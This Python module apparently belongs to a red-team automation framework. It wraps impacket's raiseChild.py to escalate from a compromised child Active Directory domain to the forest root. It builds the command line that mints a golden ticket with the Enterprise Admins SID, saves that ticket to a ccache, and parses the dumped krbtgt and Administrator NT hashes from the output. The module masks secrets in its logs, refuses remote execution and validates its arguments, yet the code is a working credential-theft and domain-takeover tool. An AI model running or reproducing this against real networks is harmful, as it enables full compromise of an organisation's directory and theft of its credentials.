"""Typed wrapper around impacket's raiseChild.py: child-domain -> forest-root escalation.

Trust abuse (MITRE ATT&CK T1134.005 / T1484.002). From Domain Admin in a CHILD domain, raiseChild
walks the intra-forest trust automatically: it reads the child krbtgt, mints a golden ticket whose
PAC carries the forest Enterprise Admins SID (519) in ExtraSids, and uses it to replicate a target
account's credentials out of the FOREST ROOT (Administrator / RID 500 by default). One run turns a
child-domain compromise into the whole forest. It needs an already-privileged child login (this is
post-exploitation, not a foothold), so it is classified `intrusive` and gated like DCSync.

This wrapper is scoped to the DUMP path ONLY. raiseChild's `-target-exec` (psexec a shell on a host
as the forest account once the attack finishes) is NOT exposed and is actively refused -- command
execution is the remote_exec tool's job. The optional `-w` writes the generated golden ticket to a
ccache for later use; the runner owns that path.

HYGIENE IS CRITICAL AND STRUCTURAL HERE. The run output is the forest root's krbtgt and the target
account's NT hash -- the golden-ticket key for the entire forest. As for the other credential tools:
the hashes leave the runner for the depot (encrypted) and NOWHERE ELSE on disk, and only COUNTS and
account NAMES reach the evidence log. parse_trust_abuse pulls the NT hash out; the account is strictly
filtered. The privileged child login is revealed from the depot at run time, masked in every logged
command, and passed verbatim only to exec.

Verified against impacket v0.13.1 raiseChild.py in turboharness-runner-1:
  * flags: `-targetRID RID` (default '500'; this is the account to dump, NOT a username -- there is
    no `-target-user`), `-w pathname` (golden ticket ccache), `-hashes LMHASH:NTHASH`, `-aesKey`,
    `-target-exec` (FORBIDDEN here). There is NO `-dc-ip` flag: the DC is discovered from the child
    domain, so dc_ip here is a policy-only field and is never placed in argv.
  * the password rides the positional `domain/username[:password]` (like dcsync; there is no -p).
    impacket's parse_identity only prompts for a password when password, hashes AND aesKey are all
    absent, so every one-secret path below runs non-interactively.
  * the dump prints, verbatim, `print('%s/%s:%s:%s:%s:::' % (domain, user, rid, lm, nt))` (lines
    1088/1181/1188) -> `DOMAIN/user:rid:lm:nt:::` on stdout; `logging.info('%s Enterprise Admin SID
    is: %s-519' ...)` marks the climb on stderr.
"""

from __future__ import annotations

import ipaddress
import re
from enum import Enum  # noqa: F401  (kept for parity with sibling tool modules)

from pydantic import BaseModel, ConfigDict, field_validator, model_validator

from ..policy.scope import ActionClass

# Child-to-forest escalation ending in a credential dump of the forest root: highest impact.
ACTION_CLASS = ActionClass.intrusive

MAX_HASHES = 1000  # raiseChild dumps a handful of accounts (child/parent krbtgt + target), not a domain

_SAFE_ARG = re.compile(r"^[A-Za-z0-9_.,:/@=-]+$")  # structural args only, never the secret
_CONTROL = re.compile(r"[\x00-\x1f\x7f]")
_HEX = re.compile(r"^[0-9a-fA-F]+$")
_FQDN = re.compile(
    r"^(?=.{1,253}$)[A-Za-z0-9_]([A-Za-z0-9_-]{0,61}[A-Za-z0-9_])?"
    r"(\.[A-Za-z0-9_]([A-Za-z0-9_-]{0,61}[A-Za-z0-9_])?)*$"
)
_USERNAME = re.compile(r"^[^-@\s\\/:*?\"<>|\x00-\x1f][^@\s\\/:*?\"<>|\x00-\x1f]{0,255}(@[A-Za-z0-9_.-]{1,253})?$")
_LOOT_ID = re.compile(r"^[A-Za-z0-9_-]{1,64}$")
_SAM = re.compile(r"^[A-Za-z0-9._ -]{1,256}\$?$")  # the account a hash belongs to (may hold spaces)
_RID = re.compile(r"^\d{1,10}$")
_BLANK_LM = "aad3b435b51404eeaad3b435b51404ee"

# raiseChild's dump line: print('%s/%s:%s:%s:%s:::') -> DOMAIN/user:rid:lm:nt::: on stdout. DOMAIN is
# a DNS name (may hold dots/hyphens); user is krbtgt or the target account.
_DUMP = re.compile(
    r"^(?P<domain>[A-Za-z0-9_.\-]{1,253})/(?P<user>[^:\r\n]{1,256}):(?P<rid>\d{1,10}):"
    r"(?P<lm>[0-9a-fA-F]{32}):(?P<nt>[0-9a-fA-F]{32}):::\s*$"
)
# logging.info('%s Enterprise Admin SID is: %s-519' ...) -> the trust climb succeeded.
_EA_SID = re.compile(r"Enterprise Admin SID is:\s*S-[\d-]+-519", re.IGNORECASE)


class TrustAbuseRequest(BaseModel):
    """A runnable child->forest escalation: the child domain + DA login, one secret, and the forest
    account RID to dump. dc_ip is the plan's policy target only (raiseChild has no -dc-ip)."""

    model_config = ConfigDict(extra="forbid")

    domain: str            # the CHILD domain (e.g. dev.corp.example)
    username: str          # a Domain Admin in the child domain
    # exactly one secret (the child DA login)
    password: str | None = None
    nt_hash: str | None = None
    lm_hash: str | None = None
    aes_key: str | None = None

    target_rid: str = "500"          # the forest-root account to dump; 500 = Administrator (default)
    dc_ip: str | None = None         # policy target only -- NEVER emitted to argv (no -dc-ip flag)
    ticket_path: str | None = None   # -w: write the generated golden ticket to this ccache (runner-owned)
    target_exec: str | None = None   # FORBIDDEN: raiseChild's psexec path; refused below

    @field_validator("domain")
    @classmethod
    def _domain(cls, value: str) -> str:
        value = value.strip().rstrip(".").lower()
        if not _FQDN.match(value) or "." not in value:
            raise ValueError("domain must be a fully qualified child AD domain, e.g. dev.corp.example")
        return value

    @field_validator("username")
    @classmethod
    def _username(cls, value: str) -> str:
        value = value.strip()
        if not _USERNAME.match(value):
            raise ValueError("username: sAMAccountName or user@domain, no spaces or control characters")
        return value

    @field_validator("target_rid")
    @classmethod
    def _target_rid(cls, value: str) -> str:
        value = str(value).strip()
        if not _RID.match(value):
            raise ValueError("target_rid: a numeric RID (e.g. 500 for Administrator)")
        return value

    @field_validator("dc_ip")
    @classmethod
    def _dc_ip(cls, value: str | None) -> str | None:
        if value is None:
            return None
        value = value.strip()
        try:
            ipaddress.ip_address(value)
        except ValueError:
            if not _FQDN.match(value.rstrip(".")):
                raise ValueError("dc_ip: an IP address or a hostname (policy target)")
        return value

    @field_validator("ticket_path")
    @classmethod
    def _ticket_path(cls, value: str | None) -> str | None:
        """A bare file name. raiseChild writes it relative to its working directory, which is the
        job's workspace; a name with a directory in it (the old check let "../../x" through) would
        put a usable golden ticket outside the directory the runner shreds."""
        if value is None:
            return None
        value = value.strip()
        if not _TICKET_FILE.match(value):
            raise ValueError("ticket_path: a file name ending in .ccache, with no directory in it")
        return value

    @field_validator("password")
    @classmethod
    def _password(cls, value: str | None) -> str | None:
        if value is None:
            return None
        if _CONTROL.search(value) or not value:
            raise ValueError("password must not be empty or contain control characters")
        return value

    @field_validator("nt_hash", "lm_hash")
    @classmethod
    def _nt(cls, value: str | None) -> str | None:
        if value is None:
            return None
        value = value.strip().lower()
        if len(value) != 32 or not _HEX.match(value):
            raise ValueError("hash must be 32 hex characters (one half of an LM:NT pair)")
        return value

    @field_validator("aes_key")
    @classmethod
    def _aes(cls, value: str | None) -> str | None:
        if value is None:
            return None
        value = value.strip().lower()
        if len(value) not in (32, 64) or not _HEX.match(value):
            raise ValueError("aes_key must be 32 (AES-128) or 64 (AES-256) hex characters")
        return value

    @model_validator(mode="after")
    def _checks(self) -> TrustAbuseRequest:
        if sum([self.password is not None, self.nt_hash is not None, self.aes_key is not None]) != 1:
            raise ValueError("give exactly one of: password, nt_hash, aes_key (the child DA login)")
        if self.lm_hash is not None and self.nt_hash is None:
            raise ValueError("lm_hash only pairs with nt_hash")
        if self.target_exec is not None:
            raise ValueError(
                "target_exec (raiseChild -target-exec) is not available here: this tool dumps the "
                "forest account's credentials only. Use the remote_exec tool for command execution."
            )
        return self

    def action_class(self) -> ActionClass:
        return ACTION_CLASS

    def _hashes(self) -> str:
        return f"{self.lm_hash or _BLANK_LM}:{self.nt_hash}"

    def _target(self, *, mask: bool = False) -> str:
        """The positional: domain/username, with the password appended when that is the secret."""
        if self.password is not None:
            return f"{self.domain}/{self.username}:{'********' if mask else self.password}"
        return f"{self.domain}/{self.username}"


class TrustAbuseSpec(BaseModel):
    """The persistable part: everything but the secret. The plan stores this and names a depot item
    (credential_id); the engine reveals the child DA login at run time and calls to_request(). dc_ip
    is the policy target (scope + egress check it); raiseChild itself finds the DC from the domain."""

    model_config = ConfigDict(extra="forbid")

    domain: str
    username: str
    credential_id: str
    target_rid: str = "500"
    dc_ip: str | None = None
    ticket_path: str | None = "forest_golden.ccache"  # -w: the forest golden ticket, saved for the depot

    _domain = field_validator("domain")(TrustAbuseRequest._domain.__func__)
    _username = field_validator("username")(TrustAbuseRequest._username.__func__)
    _target_rid = field_validator("target_rid")(TrustAbuseRequest._target_rid.__func__)
    _dc_ip = field_validator("dc_ip")(TrustAbuseRequest._dc_ip.__func__)
    _ticket_path = field_validator("ticket_path")(TrustAbuseRequest._ticket_path.__func__)

    @field_validator("credential_id")
    @classmethod
    def _credential(cls, value: str) -> str:
        value = value.strip()
        if not _LOOT_ID.match(value):
            raise ValueError("credential_id must be a depot loot id")
        return value

    def action_class(self) -> ActionClass:
        return ACTION_CLASS

    def to_request(self, **secret) -> TrustAbuseRequest:
        return TrustAbuseRequest(
            domain=self.domain, username=self.username, target_rid=self.target_rid,
            dc_ip=self.dc_ip, ticket_path=self.ticket_path, **secret,
        )


def build_argv(req: TrustAbuseRequest, *, mask: bool = False) -> list[str]:
    """The exact argument vector for raiseChild.py (dump path). mask=True stars the secret. The DC is
    discovered from the child domain (no -dc-ip); -target-exec is never emitted. argv[0] is the bare
    script name -- a PATH wrapper exists in the runner image. The runner execs this list (no shell)."""
    stars = "********"
    argv = ["raiseChild.py", "-targetRID", req.target_rid]
    if req.ticket_path is not None:
        argv += ["-w", req.ticket_path]
    if req.nt_hash is not None:
        argv += ["-hashes", stars if mask else req._hashes()]
    elif req.aes_key is not None:
        argv += ["-aesKey", stars if mask else req.aes_key]
    # the positional carries the password when that is the secret, else just domain/username
    argv += [req._target(mask=mask)]

    # the secret never faces the guard: the password lives inside the positional, the hash/aes in
    # their own element. Everything else must be structural.
    exempt = {
        req.password, req.aes_key, req._hashes() if req.nt_hash else None, stars,
        req._target(mask=False), req._target(mask=True),
    }
    for arg in argv:
        if arg in exempt:
            continue
        if not _SAFE_ARG.match(arg):
            raise ValueError(f"refusing unsafe argument: {arg!r}")
    return argv


def render_command(req: TrustAbuseRequest) -> str:
    """Command line for the operator to run by hand, with the secret masked."""
    return " ".join(build_argv(req, mask=True))


# raiseChild.py (0.13.1), run(): "Forest FQDN is: %s" and "Target User account name is %s" -- the
# realm and the account of the golden ticket it saves with -w.
_FOREST = re.compile(r"Forest FQDN is:\s*(?P<forest>\S+)", re.I)
_TARGET_USER = re.compile(r"Target User account name is\s+(?P<user>\S+)", re.I)
_TICKET_FILE = re.compile(r"^[A-Za-z0-9][A-Za-z0-9._-]{0,63}\.ccache$")


def parse_trust_abuse(text: str) -> dict:
    """Pull the dumped credentials and the climb marker out of raiseChild output. Returns
    {dumped: [{account, realm, rid, nt_hash}], enterprise_admin: bool, forest, target}.
    Only the NT hash is kept (the usable secret); the account is strictly filtered so a crafted
    name cannot smuggle anything through. Machine accounts (trailing $) are skipped; krbtgt is kept
    (it is the golden-ticket key). forest and target label the golden ticket raiseChild writes."""
    dumped: list[dict] = []
    seen: set[str] = set()
    for line in text.splitlines():
        match = _DUMP.match(line.strip())
        if not match:
            continue
        account = match.group("user").strip()
        if account.endswith("$") or "_history" in account or not _SAM.match(account):
            continue
        realm = match.group("domain").strip().lower()
        nt = match.group("nt").lower()
        key = f"{realm}\\{account.lower()}:{match.group('rid')}"
        if key in seen:
            continue
        seen.add(key)
        dumped.append({"account": account, "realm": realm, "rid": match.group("rid"), "nt_hash": nt})
        if len(dumped) >= MAX_HASHES:
            break
    forest, target = _FOREST.search(text), _TARGET_USER.search(text)
    return {"dumped": dumped, "enterprise_admin": bool(_EA_SID.search(text)),
            "forest": forest.group("forest").lower() if forest else "",
            "target": target.group("user") if target and _SAM.match(target.group("user")) else ""}
